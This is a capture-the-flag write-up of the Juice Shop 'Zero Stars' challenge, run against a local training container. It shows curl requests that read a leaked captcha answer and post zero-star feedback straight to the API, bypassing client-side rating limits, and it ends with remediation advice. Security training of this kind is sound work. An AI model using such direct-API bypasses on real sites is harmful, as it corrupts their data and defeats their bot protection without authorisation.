# 12 — Zero Stars (missing server-side range validation)

- **Challenge:** Zero Stars
- **Category:** Improper Input Validation
- **Difficulty:** 1 star
- **Status:** Solved (31 Dec 2026)
- **Target:** Local Juice Shop container only (`http://127.0.0.1:3000`)

## Vulnerability

The feedback form only offers ratings from 1 to 5 stars in the UI,
but the API does not validate the rating range on the server.
Submitting `rating: 0` directly to the API is accepted and stored.
The captcha is also weak: `GET /rest/captcha` returns the answer
in the same response as the question.

## How it was found

1. Opened the feedback form and confirmed the UI only allows
   1–5 star ratings.
2. Fetched a captcha from the API:

   ```
   curl http://127.0.0.1:3000/rest/captcha
   # {"captchaId":3,"captcha":"9-6+2","answer":"5"}
   ```

   Note the response leaks the captcha answer.
3. Submitted feedback directly to the API with rating 0:

   ```
   curl -X POST http://127.0.0.1:3000/api/Feedbacks \
     -H "Content-Type: application/json" \
     -d '{"comment":"Zero stars, devastating feedback",
          "rating":0,"captchaId":3,"captcha":"5"}'
   ```

4. The server accepted and stored the zero-star feedback
   (`"status":"success"`, `"rating":0`), solving the challenge.

## Evidence

- Request: `POST /api/Feedbacks` with `"rating":0`
- Response: `{"status":"success","data":{...,"rating":0,...}}`

## Impact

Missing server-side range validation lets attackers store values
the business never intended: zero or negative ratings, negative
quantities/prices, or oversized amounts. It also skews data
integrity (average ratings, reports). A captcha that leaks its own
answer provides no bot protection.

## Remediation

- Validate rating range (1–5) on the server and reject anything
  outside it.
- Never return the captcha answer to the client; verify it
  server-side only.
- Apply the same server-side validation to every numeric field
  (price, quantity, discount, rating).
